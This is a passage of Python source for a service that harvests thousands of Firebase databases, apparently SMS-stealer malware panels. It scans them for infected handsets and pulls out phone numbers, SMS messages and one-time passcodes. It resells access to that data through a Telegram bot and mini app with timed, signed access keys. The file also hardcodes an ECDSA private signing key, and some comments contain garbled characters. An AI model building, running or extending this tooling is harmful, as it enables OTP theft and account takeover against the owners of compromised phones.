    """Panels that actually answered with clients the last time they were seen.

    The fleet service owns the authoritative health map (it sweeps every
    harvested panel), so prefer its answers when it has run at least once."""
    nodes = load_nodes()
    try:
        fh = getattr(FLEET, "health", None) if FLEET is not None else None
    except Exception:                               # noqa: BLE001
        fh = None
    if fh:
        def _count(v):
            # the fleet service may publish [count, ts] or a bare int
            if isinstance(v, (list, tuple)):
                return int(v[0]) if v else 0
            try:
                return int(v or 0)
            except (TypeError, ValueError):
                return 0
        alive = [_count(fh.get(u)) for u in nodes]
        ranked = [u for u, n in sorted(zip(nodes, alive), key=lambda p: -p[1])
                  if n > 0]
        if ranked:
            return ranked[:(limit or MAX_SCAN_NODES)]
    h = load_health()
    ranked = sorted(((h.get(u, {}).get("n") or 0), u) for u in nodes)
    live = [u for n, u in reversed(ranked) if n > 0]
    cap = limit or MAX_SCAN_NODES
    if live:
        return live[:cap]
    return nodes[:cap]


def _probe_node(url: str):
    try:
        req = _UrlReq(url.rstrip("/") + "/clients.json?shallow=true",
                      headers={"User-Agent": "Mozilla/5.0 (compatible; QXP/1.0)"})
        with _urlopen(req, timeout=NODE_TIMEOUT) as r:
            raw = r.read(800000)
        j = json.loads(raw or b"null")
        return url, (len(j) if isinstance(j, dict) else 0)
    except Exception:                               # noqa: BLE001
        return url, 0


def verify_pass(budget: float = 240.0) -> int:
    """Probe the panels that were never checked (or are stale)."""
    h = load_health()
    now = time.time()
    todo = [u for u in load_nodes() if now - (h.get(u, {}).get("at") or 0) > VERIFY_TTL]
    todo.sort(key=lambda u: h.get(u, {}).get("at") or 0)
    if not todo:
        return 0
    started = time.time()
    done = 0
    live = sum(1 for v in h.values() if (v.get("n") or 0) > 0)
    ex = ThreadPoolExecutor(max_workers=VERIFY_CONCURRENCY)
    try:
        futures = [ex.submit(_probe_node, u) for u in todo]
        for fut in as_completed(futures):
            try:
                url, n = fut.result()
            except Exception:                       # noqa: BLE001
                continue
            if n:
                live += 1
            h[url] = {"n": n, "at": time.time()}
            done += 1
            if done % 400 == 0:
                save_health()
                log("node verify %d/%d 路 live %d" % (done, len(todo), live))
                try:
                    mirror_publish_nodes(force=True)
                except Exception:                   # noqa: BLE001
                    pass
            if time.time() - started > budget:
                break
    finally:
        ex.shutdown(wait=False, cancel_futures=True)
    save_health()
    try:
        mirror_publish_nodes(force=True)
    except Exception:                               # noqa: BLE001
        pass
    log("node verify pass done 路 %d probed 路 live %d" % (done, live))
    return done


def verify_worker():
    while True:
        try:
            if verify_pass() == 0:
                time.sleep(600)
        except Exception as exc:                    # noqa: BLE001
            log("verify worker: %s" % str(exc)[:120])
            time.sleep(120)


def extract_nodes(text: str) -> list[str]:
    if not text:
        return []
    found = re.findall(r"https?://[^\s\"'<>,\)\]]+", text)
    # channel dumps and firebase config snippets very often carry brand-new
    # panels as a bare hostname -- catch those too, but never a sub-domain
    # fragment of a url we already have
    found += re.findall(
        r"(?<![.\w\-/])((?:[a-z0-9][a-z0-9\-]{0,62}\.)+"
        r"(?:firebaseio\.com|firebasedatabase\.app))", text, flags=re.I)
    out = []
    for f in found:
        n = normalize_node(f)
        if n:
            out.append(n)
    return list(dict.fromkeys(out))



# ==============================================================================
#  SIGNED ACCESS KEYS  (ECDSA P-256)
#  The mini app verifies these in the browser with WebCrypto 鈥� no backend call,
#  no shared secret on the client, and the 3 hour window can't be refreshed
#  by reloading the page.
# ==============================================================================

_P  = 0xffffffff00000001000000000000000000000000ffffffffffffffffffffffff
_A  = _P - 3
_GX = 0x6b17d1f2e12c4247f8bce6e563a440f277037d812deb33a0f4a13945d898c296
_GY = 0x4fe342e2fe1a7f9b8ee7eb4a7c0f9e162bce33576b315ececbb6406837bf51f5
_N  = 0xffffffff00000000ffffffffffffffffbce6faada7179e84f3b9cac2fc632551

# signing key 鈥� the matching public key is embedded in index.html
KEY_D = 71015269194481936658016878186621368878975748151752812174884342578703809423896
KEY_X = 81299042561116913826647592387909311852524929520173740871798560934805046521560
KEY_Y = 6306268429851906831219344663902591641466932252886010588025624728760367124262


def _ec_add(p, q):
    if p is None:
        return q
    if q is None:
        return p
    x1, y1 = p
    x2, y2 = q
    if x1 == x2 and (y1 + y2) % _P == 0:
        return None
    if p == q:
        lam = (3 * x1 * x1 + _A) * pow(2 * y1, -1, _P) % _P
    else:
        lam = (y2 - y1) * pow(x2 - x1, -1, _P) % _P
    x3 = (lam * lam - x1 - x2) % _P
    return (x3, (lam * (x1 - x3) - y1) % _P)


def _ec_mul(k, pt=(_GX, _GY)):
    res = None
    while k:
        if k & 1:
            res = _ec_add(res, pt)
        pt = _ec_add(pt, pt)
        k >>= 1
    return res


def _ecdsa_sign(msg: bytes) -> bytes:
    z = int.from_bytes(hashlib.sha256(msg).digest(), "big")
    while True:
        k = secrets.randbelow(_N - 1) + 1
        r = _ec_mul(k)[0] % _N
        if not r:
            continue
        s = pow(k, -1, _N) * (z + r * KEY_D) % _N
        if s:
            return r.to_bytes(32, "big") + s.to_bytes(32, "big")


def _b64u(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def mint_token(uid: int, hours: float, exp: int) -> str:
    payload = "%d.%d.%s" % (int(uid), int(exp), ("%g" % float(hours)))
    body = payload.encode()
    return "QXO1." + _b64u(body) + "." + _b64u(_ecdsa_sign(body))


def decode_token(token: str) -> dict:
    """Decode only (the browser does the signature check)."""
    raw = str(token or "").strip()
    if raw.startswith("QXO1."):
        raw = raw[5:]
    try:
        head = raw.split(".")[0]
        head += "=" * (-len(head) % 4)
        text = base64.urlsafe_b64decode(head).decode()
        uid, exp, hours = text.split(".")
        return {"uid": int(uid), "exp": int(exp), "hours": float(hours)}
    except Exception:
        return {}


def is_token(value: str) -> bool:
    return str(value or "").strip().startswith("QXO1.")


# ==============================================================================
#  USERS + KEYS
# ==============================================================================

KEY_ALPHABET = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"


def new_key_string() -> str:
    raw = "".join(random.choice(KEY_ALPHABET) for _ in range(16))
    return "-".join(raw[i:i + 4] for i in range(0, 16, 4))


def normalize_key(key: str) -> str:
    if is_token(key):
        return str(key).strip()
    raw = "".join(ch for ch in str(key or "").upper() if ch.isalnum())
    if len(raw) == 16:
        return "-".join(raw[i:i + 4] for i in range(0, 16, 4))
    return str(key or "").strip().upper()


def load_keys() -> dict:
    with _lock:
        data = _read_json(KEYS_FILE, {})
        # copy: the cache holds the canonical object, callers mutate freely
        return dict(data) if isinstance(data, dict) else {}


def save_keys(db: dict) -> None:
    with _lock:
        _write_json(KEYS_FILE, db)


def load_users() -> dict:
    with _lock:
        data = _read_json(USERS_FILE, {})
        return dict(data) if isinstance(data, dict) else {}


def save_users(db: dict) -> None:
    with _lock:
        _write_json(USERS_FILE, db)


def get_user(uid: int) -> dict:
    users = load_users()
    rec = users.get(str(uid))
    if not isinstance(rec, dict):
        rec = None
    return rec or {}


def upsert_user(uid: int, **fields) -> dict:
    # read-modify-write must be atomic: updates now run concurrently, and two
    # simultaneous upserts used to lose one of the two records
    with _lock:
        users = load_users()
        rec = users.get(str(uid))
        if not isinstance(rec, dict):
            rec = {"uid": int(uid), "created_at": time.time(), "access_started_at": 0.0,
                   "hours": FREE_HOURS, "banned": False, "username": "",
                   "first_name": "", "referred_by": 0, "refs": []}
        rec.update(fields)
        users[str(uid)] = rec
        save_users(users)
        return rec


def current_key(uid: int) -> str:
    """A fresh signed key for the state the user is in right now."""
    st = access_state(uid)
    hours = float(st.get("hours") or FREE_HOURS)
    remaining = float(st.get("remaining") or hours * 3600.0)
    if st.get("started") and not st.get("valid"):
        remaining = 0.0
    return mint_token(uid, hours, int(time.time() + max(0.0, remaining)))


def _key_hash(key: str) -> str:
    """The exact fingerprint the mini app computes: sha256 of the uppercased
    alphanumeric form of the key (hyphens stripped)."""
    raw = "".join(ch for ch in str(key or "").upper() if ch.isalnum())
    return hashlib.sha256(raw.encode()).hexdigest()


def access_id(key: str, uid: int = 0) -> str:
    """Stable id under /qxo_access + /qxo_jr for one user.

    A signed link (QXO1.鈥�) cannot be hashed: ECDSA signatures are random, so
    `current_key(uid)` mints a *different* string every second and the hash
    would never match the one the Mini App computed from its own url.  That
    is exactly why the console sat on "Join to unlock" forever -- every
    access record was published under a hash nobody would ever look up.

    Tokens therefore key on the user id they carry, plain 16-char keys keep
    the sha256 fingerprint (that is what a hand-typed key resolves to).
    """
    raw = str(key or "").strip()
    if raw.startswith("QXO1."):
        info = decode_token(raw)
        u = int(info.get("uid") or uid or 0)
        if u:
            return "u%d" % u
    if not raw and uid:
        return "u%d" % int(uid)
    return _key_hash(normalize_key(raw))


def access_uid(aid: str) -> int:
    """Inverse of access_id() for the uid-keyed form ("u1234" -> 1234)."""
    s = str(aid or "").strip()
    if s.startswith("u") and s[1:].isdigit():
        return int(s[1:])
    return 0


def mirror_publish(key: str, hours: float = FREE_HOURS,
                   revoked: bool = False) -> None:
    """Publish a key to the public Firebase mirror the mini app reads.

    The mini app hashes whatever is typed into the gate and looks the hash up
    under /qxo_keys.  Writing the record here means a key minted inside the bot
    -- including the admin panel's custom keys -- resolves in *any* build of the
    mini app, even an older static deployment that never calls /api/verify.
    Fire-and-forget on a daemon thread so minting never waits on the network.
    """
    if not KEY_MIRROR:
        return
    h = _key_hash(key)
    body = json.dumps({"h": float(hours or FREE_HOURS),
                       "r": bool(revoked)}).encode()
    url = "%s/%s.json" % (KEY_MIRROR.rstrip("/"), h)

    def _go():
        try:
            req = _UrlReq(url, data=body, method="PUT",
                          headers={"Content-Type": "application/json"})
            with _urlopen(req, timeout=8) as r:
                r.read()
        except Exception as e:                      # noqa: BLE001
            log("mirror publish failed for %s: %s" % (key, e))

    threading.Thread(target=_go, daemon=True).start()


def mirror_backfill() -> None:
    """Push every key already in keys.json to the mirror, once, at startup."""
    try:
        db = load_keys()
    except Exception:                               # noqa: BLE001
        return
    n = 0
    for rec in db.values():
        k = rec.get("key")
        if not k:
            continue
        mirror_publish(k, rec.get("hours") or FREE_HOURS,
                       bool(rec.get("revoked")))
        n += 1
        if n % 40 == 0:
            time.sleep(0.4)
    if n:
        log("mirror backfill: %d keys published" % n)


_node_sync = {"sig": "", "at": 0.0}


def mirror_node_list(limit_live: int = 1200, limit_new: int = 250) -> list[str]:
    """What the Mini App should scan next: proven panels first.

    Publishing all ~21k harvested panels would mean a 1 MB poll every 20 s on
    a phone and a scan that crawls through dead hosts.  Verified panels that
    returned clients go out in full (ranked by device count); while the pool is
    still thin, a slice of unchecked panels rides along so it keeps growing.
    """
    nodes = load_nodes()
    h = getattr(FLEET, "health", None) or load_health()
    live, unknown = [], []
    for u in nodes:
        rec = h.get(u)
        if rec is None:
            unknown.append(u)
        elif (rec.get("n") or 0) > 0:
            live.append((rec.get("n") or 0, u))
    live.sort(key=lambda x: -x[0])
    out = [u for _, u in live[:limit_live]]
    if len(out) < 400:
        seen = set(out)
        for u in unknown:
            if len(out) >= limit_live + limit_new:
                break
            if u not in seen:
                out.append(u)
    return out


def mirror_publish_nodes(force: bool = False, wait: bool = False) -> bool:
    """Push the live Firebase node list to the public mirror.

    The Mini App is a static page: it cannot ask this process for anything.
    So every time the admin adds/removes a panel (or the list drifts) we PUT
    the whole list here and the client merges it in on its next poll.  Returns
    True when a write was actually dispatched.  `wait=True` blocks until the
    write lands -- used by the one-shot CLI so the process can't exit first.
    """
    if not NODE_MIRROR:
        return False
    try:
        nodes = mirror_node_list()
    except Exception:                               # noqa: BLE001
        return False
    payload = {"_at": int(time.time())}
    for u in nodes:
        payload[node_id(u)] = u
    blob = json.dumps(payload, sort_keys=True)
    sig = hashlib.sha1(blob.encode()).hexdigest()
    if not force and sig == _node_sync["sig"]:
        return False
    _node_sync["sig"] = sig
    _node_sync["at"] = time.time()
    url = NODE_MIRROR + ".json"

    def _go():
        try:
            req = _UrlReq(url, data=blob.encode(), method="PUT",
                          headers={"Content-Type": "application/json"})
            with _urlopen(req, timeout=12) as r:
                r.read()
            log("node mirror: %d nodes published" % len(nodes))
        except Exception as e:                      # noqa: BLE001
            _node_sync["sig"] = ""                  # retry on the next tick
            log("node mirror publish failed: %s" % str(e)[:120])

    if wait:
        _go()
    else:
        threading.Thread(target=_go, daemon=True).start()
    return True


def node_mirror_worker():
    """Keeps the public node list fresh (cheap: no-op when nothing changed)."""
    while True:
        try:
            mirror_publish_nodes()
        except Exception:                           # noqa: BLE001
            pass
        time.sleep(max(5, NODE_SYNC_SECONDS))


_DKEY_CACHE: dict[int, str] = {}


def display_key(uid: int) -> str:
    """Short human key shown on the start screen -- XXXX-XXXX-XXXX-XXXX.

    It is a real record in the key store pointing at the same user, so typing
    it into the mini app resolves to the same access window as the signed
    token.  Generated once per user and then frozen.

    The lookup is memoised: this runs on every /start, and the old version
    parsed keys.json three times (get_user, find_key, load_keys) plus wrote it
    back -- a few hundred milliseconds for a large key store.
    """
    uid = int(uid or 0)
    rec = get_user(uid)
    with _lock:
        db = load_keys()
        dkey = normalize_key(rec.get("dkey") or "")
        if dkey and dkey in db:
            _DKEY_CACHE[uid] = dkey
            return dkey
        cached = _DKEY_CACHE.get(uid)
        if cached and cached in db:
            return cached
        for _ in range(8):
            cand = new_key_string()
            if cand not in db:
                dkey = cand
                break
        else:  # pragma: no cover
            dkey = new_key_string()
        db[dkey] = {
            "key": dkey,
            "user_id": uid,
            "username": (rec.get("username") or "").lstrip("@"),
            "hours": float(rec.get("hours") or FREE_HOURS),
            "kind": "free",
            "created_at": time.time(),
            "device": "",
            "revoked": False,
            "uses": 0,
            "last_used": 0.0,
            "alias": True,
        }
        save_keys(db)
        upsert_user(uid, dkey=dkey)
        _DKEY_CACHE[uid] = dkey
    mirror_publish(dkey, float(rec.get("hours") or FREE_HOURS))
    return dkey


def issue_key(uid: int, username: str = "", hours: float = FREE_HOURS,
              kind: str = "free", force: bool = False) -> dict:
    """Mint (or reuse) the access key of a user."""
    with _lock:
        db = load_keys()
        if not force:
            for rec in db.values():
                if (int(rec.get("user_id") or 0) == int(uid)
                        and not rec.get("revoked")
                        and rec.get("kind") == kind):
                    return rec
        key = current_key(uid)
        rec = {
            "key": key,
            "user_id": int(uid or 0),
            "username": (username or "").lstrip("@"),
            "hours": float(hours),
            "kind": kind,
            "created_at": time.time(),
            "device": "",
            "revoked": False,
            "uses": 0,
            "last_used": 0.0,
        }
        db[key] = rec
        save_keys(db)
    mirror_publish(key, float(hours))
    return rec


GHOST_BASE = 780000000


def ghost_uid() -> int:
    """A private user id for an unbound admin key, so two custom keys never
    share one access window."""
    users = load_users()
    n = GHOST_BASE
    while str(n) in users:
        n += 1
    return n


def make_custom_key(hours: float, note: str = "", bound_uid: int = 0) -> dict:
    """Mint an admin key that the mini app accepts as-is.

    The key owns a real user record, so /api/verify opens exactly `hours` of
    access the first time it is typed in -- no 3 hour cap, no referral maths,
    and the timer starts on first login just like a normal key."""
    hours = max(0.5, min(24.0 * 365, float(hours or FREE_HOURS)))
    uid = int(bound_uid or 0) or ghost_uid()
    upsert_user(uid, hours=hours, access_started_at=0.0, plan="custom",
                custom=True, note=(note or "")[:60], first_name="Custom Key")
    db = load_keys()
    key = new_key_string()
    for _ in range(10):
        if key not in db:
            break
        key = new_key_string()
    rec = {
        "key": key, "user_id": uid, "username": "",
        "hours": hours, "kind": "custom", "created_at": time.time(),
        "device": "", "revoked": False, "uses": 0, "last_used": 0.0,
        "note": (note or "")[:60], "created_by": int(OWNER_ID or 0),
    }
    db[key] = rec
    save_keys(db)
    upsert_user(uid, key=key, dkey=key)
    mirror_publish(key, hours)
    log("custom key %s (%.1fh) -> uid %d" % (key, hours, uid))
    return rec


def custom_keys(limit: int = 8) -> list[dict]:
    db = load_keys()
    rows = [r for r in db.values() if r.get("kind") == "custom"]
    rows.sort(key=lambda r: float(r.get("created_at") or 0.0), reverse=True)
    return rows[:limit]


def key_status(rec: dict) -> str:
    if rec.get("revoked"):
        return "revoked"
    st = access_state(int(rec.get("user_id") or 0))
    if not st.get("started"):
        return "unused"
    return "active" if st.get("valid") else "expired"


def revoke_key(key: str) -> bool:
    db = load_keys()
    canon = normalize_key(key)
    if canon not in db:
        return False
    db[canon]["revoked"] = True
    db[canon]["revoked_at"] = time.time()
    save_keys(db)
    mirror_publish(canon, db[canon].get("hours") or FREE_HOURS, revoked=True)
    return True


def find_key(key: str) -> dict | None:
    db = load_keys()
    canon = normalize_key(key)
    if canon in db:
        return db[canon]
    if is_token(canon):
        return None
    if canon in db:
        return db[canon]
    fp = "".join(ch for ch in canon if ch.isalnum())
    for k, v in db.items():
        if "".join(ch for ch in k if ch.isalnum()) == fp:
            return v
    return None


def user_expiry(rec: dict) -> float:
    start = float(rec.get("access_started_at") or 0.0)
    hours = float(rec.get("hours") or FREE_HOURS)
    if not start:
        return 0.0
    return start + hours * 3600.0


def start_access(uid: int) -> dict:
    """Start the free window exactly once per user."""
    rec = get_user(uid)
    if not rec:
        rec = upsert_user(uid)
    if not float(rec.get("access_started_at") or 0.0):
        rec = upsert_user(uid, access_started_at=time.time(),
                          hours=float(rec.get("hours") or FREE_HOURS))
    return rec


def access_state(uid: int) -> dict:
    rec = get_user(uid)
    if is_owner(uid):
        # owners never get locked out of their own console
        return {"known": True, "valid": True, "remaining": FREE_HOURS * 3600.0,
                "started": True, "banned": False, "hours": FREE_HOURS}
    if not rec:
        return {"known": False, "valid": False, "remaining": 0.0,
                "started": False, "banned": False, "hours": FREE_HOURS}
    if rec.get("banned"):
        return {"known": True, "valid": False, "remaining": 0.0, "started": True,
                "banned": True, "hours": float(rec.get("hours") or FREE_HOURS)}
    start = float(rec.get("access_started_at") or 0.0)
    if not start:
        return {"known": True, "valid": True, "remaining": float(rec.get("hours") or FREE_HOURS) * 3600.0,
                "started": False, "banned": False, "hours": float(rec.get("hours") or FREE_HOURS)}
    remaining = user_expiry(rec) - time.time()
    return {"known": True, "valid": remaining > 0, "remaining": max(0.0, remaining),
            "started": True, "banned": False, "hours": float(rec.get("hours") or FREE_HOURS)}


def extend_user(uid: int, minutes: float) -> bool:
    """Top up the current window 鈥� never beyond the 3 hour cap."""
    rec = get_user(uid)
    if not rec:
        return False
    hours = min(FREE_HOURS,
                float(rec.get("hours") or FREE_HOURS) + float(minutes) / 60.0)
    fields = {"hours": round(hours, 4)}
    if not rec.get("access_started_at"):
        fields["access_started_at"] = time.time()
    upsert_user(uid, **fields)
    return True


def reset_user(uid: int) -> bool:
    rec = get_user(uid)
    if not rec:
        return False
    upsert_user(uid, access_started_at=time.time(),
                hours=float(rec.get("hours") or FREE_HOURS))
    return True


def fmt_hours(hours: float) -> str:
    """3 -> '3 Hours', 24 -> '1 Day', 168 -> '7 Days'."""
    try:
        h = float(hours or 0)
    except Exception:
        h = 0.0
    if h >= 24 and h % 24 == 0:
        d = int(h // 24)
        return "1 Day" if d == 1 else "%d Days" % d
    if h == int(h):
        h = int(h)
        return "1 Hour" if h == 1 else "%d Hours" % h
    return "%.1f Hours" % h


def fmt_remaining(seconds: float) -> str:
    seconds = max(0, int(seconds))
    h, rem = divmod(seconds, 3600)
    m, s = divmod(rem, 60)
    if h:
        return "%dh %02dm" % (h, m)
    if m:
        return "%dm %02ds" % (m, s)
    return "%ds" % s


# ---------------------------------------------------------------- token ---

def _sign(body: str) -> str:
    return hmac.new(SECRET, body.encode(), hashlib.sha256).hexdigest()[:32]


def make_token(key: str, device: str) -> str:
    exp = int(time.time() + TOKEN_TTL_HOURS * 3600)
    body = "%s|%s|%d" % (normalize_key(key), device, exp)
    return "%s|%s" % (body, _sign(body))


def read_token(token: str) -> dict | None:
    parts = (token or "").split("|")
    if len(parts) != 4:
        return None
    key, device, exp, sig = parts
    body = "%s|%s|%s" % (key, device, exp)
    if not hmac.compare_digest(_sign(body), sig):
        return None
    try:
        if int(exp) < time.time():
            return None
    except ValueError:
        return None
    return {"key": key, "device": device, "exp": int(exp)}


def device_fp(raw: str) -> str:
    return hashlib.sha256((raw or "anon").encode()).hexdigest()[:12].upper()


# ==============================================================================
#  FIREBASE READER
# ==============================================================================

_LOOP: asyncio.AbstractEventLoop | None = None
_LOOP_LOCK = threading.Lock()


def get_loop() -> asyncio.AbstractEventLoop:
    """Single background event loop shared by flask requests and the bot."""
    global _LOOP
    with _LOOP_LOCK:
        if _LOOP is None or _LOOP.is_closed():
            _LOOP = asyncio.new_event_loop()
            threading.Thread(target=_LOOP.run_forever, name="loop",
                             daemon=True).start()
        return _LOOP


def run_coro(coro, timeout: float = 90):
    return asyncio.run_coroutine_threadsafe(coro, get_loop()).result(timeout=timeout)



_PROXY_CACHE = {"done": False, "value": None}


def outbound_proxy():
    """Honour standard proxy env vars when the host needs one, else direct."""
    if _PROXY_CACHE["done"]:
        return _PROXY_CACHE["value"]
    # env vars do not change while the process runs; this used to walk six
    # names on every single Bot API call
    value = None
    for key in ("HTTPS_PROXY", "https_proxy", "ALL_PROXY", "all_proxy",
                "HTTP_PROXY", "http_proxy"):
        val = os.environ.get(key)
        if val:
            value = val
            break
    _PROXY_CACHE["value"] = value
    _PROXY_CACHE["done"] = True
    return value


_HTTP_SESSIONS: dict[int, aiohttp.ClientSession] = {}


async def http() -> aiohttp.ClientSession:
    """One pooled session per event loop (scanner loop + bot loop are separate).

    The session is attached to the loop object itself: keying on id(loop)
    handed back a *closed* session whenever the interpreter reused the id of a
    collected loop, which surfaced as random "Session is closed" replies.
    """
    loop = asyncio.get_running_loop()
    sess = getattr(loop, "_zaka_http", None)
    if sess is None or sess.closed:
        sess = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=NODE_TIMEOUT),
            headers={"User-Agent": "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 "
                                   "(KHTML, like Gecko) Chrome/122 Mobile Safari/537.36"},
            connector=aiohttp.TCPConnector(limit=120, ttl_dns_cache=300),
        )
        try:
            loop._zaka_http = sess
        except Exception:                           # noqa: BLE001
            _HTTP_SESSIONS[id(loop)] = sess
    return sess


async def fb_get(url: str, max_bytes: int = 3_000_000):
    """GET a firebase endpoint with a hard size cap so one huge panel
    can never blow the container's memory."""
    try:
        sess = await http()
        async with sess.get(url, proxy=outbound_proxy()) as resp:
            if resp.status != 200:
                return None
            raw = await resp.content.read(max_bytes + 1)
            if len(raw) > max_bytes:
                return None
            try:
                return json.loads(raw)
            except Exception:
                return None
    except Exception:
        return None


def endpoint(base: str, path: str = "", query: str = "") -> str:
    url = base.rstrip("/")
    if path:
        url += "/" + path.strip("/")
    url += ".json"
    if query:
        url += "?" + query
    return url


def pick(info: dict, *keys):
    for k in keys:
        v = info.get(k)
        if v not in (None, "", "-", 0, "0"):
            return v
    return None


def clean_number(raw) -> str:
    digits = re.sub(r"\D", "", str(raw or ""))
    if len(digits) == 12 and digits.startswith("91"):
        digits = digits[2:]
    elif len(digits) == 11 and digits.startswith("0"):
        digits = digits[1:]
    if len(digits) == 10 and digits[0] in "6789":
        return digits
    return ""


def device_name(info: dict, cid: str) -> str:
    v = pick(info, "modelName", "model", "deviceName", "name", "brand")
    return str(v).strip() if v else str(cid)[:18]


def msg_body(m: dict) -> str:
    v = pick(m, "body", "message", "msg", "text", "content", "sms", "smsBody",
             "messageBody", "SMS", "msgBody")
    return str(v).strip() if v else ""


def msg_sender(m: dict) -> str:
    v = pick(m, "sender", "from", "address", "number", "originatingAddress", "fromNumber")
    return str(v).strip() if v else ""


def msg_time(m: dict, fallback: str = "") -> str:
    for k in ("time", "timestamp", "date", "receivedAt", "ts"):
        v = m.get(k)
        if v:
            try:
                ts = float(v)
                if ts > 1e11:
                    ts /= 1000.0
                return datetime.fromtimestamp(ts).strftime("%d %b 路 %H:%M")
            except (TypeError, ValueError):
                return str(v)[:24]
    if fallback:
        try:
            ts = float(fallback)
            if ts > 1e11:
                ts /= 1000.0
            return datetime.fromtimestamp(ts).strftime("%d %b 路 %H:%M")
        except (TypeError, ValueError):
            pass
    return ""


def extract_otp(body: str) -> str:
    m = re.search(r"\b(\d{4,8})\b", body or "")
    return m.group(1) if m else ""


def sort_token(k):
    s = str(k)
    try:
        return (0, int(s), "")
    except (TypeError, ValueError):
        return (1, 0, s)


def newest(msgs, limit: int = SMS_LIMIT):
    if isinstance(msgs, list):
        pairs = [(str(i), v) for i, v in enumerate(msgs) if isinstance(v, dict)]
        return pairs[-limit:][::-1]
    if not isinstance(msgs, dict):
        return []
    keys = sorted(msgs.keys(), key=sort_token, reverse=True)
    out = []
    for k in keys[:limit]:
        if isinstance(msgs.get(k), dict):
            out.append((str(k), msgs[k]))
    return out


async def fetch_clients(node: str, sem: asyncio.Semaphore):
    """-> (clients, alive)"""
    async with sem:
        alive = False
        for path in ("clients", "devices"):
            data = await fb_get(endpoint(node, path,
                                         'orderBy="$key"&limitToLast=%d' % MAX_PER_NODE))
            if data is not None:
                alive = True
            if isinstance(data, dict) and data:
                return data, True
        for path in ("clients", "devices"):
            data = await fb_get(endpoint(node, path), max_bytes=1_200_000)
            if data is not None:
                alive = True
            if isinstance(data, dict) and data:
                return data, True
        return {}, alive



_PHONE_FIELDS = ("number", "phone", "phoneNumber", "mobNo", "mob_no", "mobile",
                 "to", "fromNumber", "sender", "address", "simNumber")
_NESTED_BOXES = ("sendSms", "sendsms", "send_sms", "command", "commands",
                 "action", "webhookEvent", "smsCommand", "sms", "device",
                 "info", "sim", "simInfo", "details", "data")


def nested_number(info: dict) -> str:
    """Most panels do not keep the handset number at the top level -- it sits
    inside sendSms / command / action / webhookEvent.  Walk those boxes."""
    if not isinstance(info, dict):
        return ""
    for box in _NESTED_BOXES:
        v = info.get(box)
        if not isinstance(v, dict):
            continue
        for f in _PHONE_FIELDS:
            got = clean_number(v.get(f))
            if got:
                return got
        for deeper in v.values():
            if isinstance(deeper, dict):
                for f in _PHONE_FIELDS:
                    got = clean_number(deeper.get(f))
                    if got:
                        return got
    for f in _PHONE_FIELDS:
        got = clean_number(info.get(f))
        if got:
            return got
    return ""


def _truthy(v) -> bool:
    return v is True or str(v).strip().lower() in ("true", "1", "online", "on",
                                                   "active", "connected")


def _recent(v, hours: float = 2.0) -> bool:
    try:
        ts = float(v)
    except (TypeError, ValueError):
        return False
    if ts > 1e11:
        ts /= 1000.0
    return abs(time.time() - ts) < hours * 3600


async def scan_node(node: str, sem: asyncio.Semaphore):
    """-> list of devices, or None when the panel is dead / unreachable."""
    clients, alive = await fetch_clients(node, sem)
    if not alive:
        return None
    if not isinstance(clients, dict):
        return []
    nid = node_id(node)
    label = node_label(node)
    out = []
    for cid, info in clients.items():
        if not isinstance(info, dict):
            continue
        number = clean_number(pick(info, "mobNo", "mob_no", "mobile", "phoneNumber",
                                   "phone", "number")) or nested_number(info)
        raw = info
        battery = pick(raw, "battery", "batteryLevel", "batteryPercentage")
        try:
            if isinstance(battery, str):
                battery = int(re.sub(r"\D", "", battery) or 0)
        except ValueError:
            battery = 0
        out.append({
            "id": "%s:%s" % (nid, cid),
            "cid": str(cid),
            "node": nid,
            "panel": label,
            "name": device_name(info, str(cid)),
            "number": number,
            "online": (_truthy(info.get("status")) or _truthy(info.get("online"))
                       or _recent(pick(raw, "lastMessageTime", "lastSeen",
                                       "last_seen", "updatedAt", "timestamp"))),
            "model": str(pick(raw, "modelName", "model", "deviceName") or "鈥�"),
            "android": str(pick(raw, "android", "androidVersion", "os", "sdk") or "鈥�"),
            "network": str(pick(raw, "network", "operator", "sim", "carrier") or "鈥�"),
            "battery": int(battery) if battery else 0,
            "last_seen": str(pick(raw, "lastSeen", "updatedAt", "last_seen") or ""),
        })
        if len(out) >= MAX_PER_NODE:
            break
    return out


_cache_lock = threading.RLock()
_cache = {
    "devices": {},
    "nodes": {},
    "ts": 0.0,
    "scanned_at": "",
    "node_count": 0,
    "ok_nodes": 0,
}


_dead_nodes: dict[str, float] = {}
DEAD_TTL = 6 * 3600
SCAN_BATCH = 48


async def scan_all(nodes: list[str], recheck_dead: bool = False,
                   concurrency: int = 0) -> dict:
    """Batched sweep. Panels that answer nothing are parked for DEAD_TTL so
    the container never re-scrapes 600 dead databases every cycle."""
    now = time.time()
    active = [n for n in nodes
              if recheck_dead or _dead_nodes.get(n, 0) <= now - DEAD_TTL]
    skipped = len(nodes) - len(active)

    sem = asyncio.Semaphore(int(concurrency or SCAN_CONCURRENCY))
    devices: dict[str, dict] = {}
    per_node: dict[str, int] = {}
    ok = 0
    for start in range(0, len(active), SCAN_BATCH):
        chunk = active[start:start + SCAN_BATCH]
        results = await asyncio.gather(*[scan_node(n, sem) for n in chunk],
                                       return_exceptions=True)
        for node, res in zip(chunk, results):
            if isinstance(res, Exception) or res is None:
                per_node[node] = 0
                if not isinstance(res, Exception):
                    _dead_nodes[node] = time.time()
                continue
            _dead_nodes.pop(node, None)
            if res:
                ok += 1
            per_node[node] = len(res)
            for d in res:
                devices[d["id"]] = d
        gc.collect()
    return {"devices": devices, "per_node": per_node, "ok_nodes": ok,
            "skipped": skipped}


def refresh_cache(force: bool = False) -> dict:
    with _cache_lock:
        fresh = (time.time() - _cache["ts"]) < SCAN_INTERVAL
        if fresh and not force and _cache["devices"]:
            return _cache
    nodes = live_nodes()
    started = time.time()
    data = run_coro(scan_all(nodes), timeout=240)
    devices = data["devices"]
    if len(devices) > MAX_DEVICES:
        ordered = sorted(devices.values(), key=lambda d: (not d["online"], not d["number"]))
        devices = {d["id"]: d for d in ordered[:MAX_DEVICES]}
        log("device cache capped at %d (found %d)" % (MAX_DEVICES, len(data["devices"])))
    with _cache_lock:
        _cache["devices"] = devices
        _cache["nodes"] = data["per_node"]
        _cache["ok_nodes"] = data["ok_nodes"]
        _cache["node_count"] = len(nodes)
        _cache["ts"] = time.time()
        _cache["scanned_at"] = datetime.now().strftime("%H:%M:%S")
        _cache["cost"] = round(time.time() - started, 1)
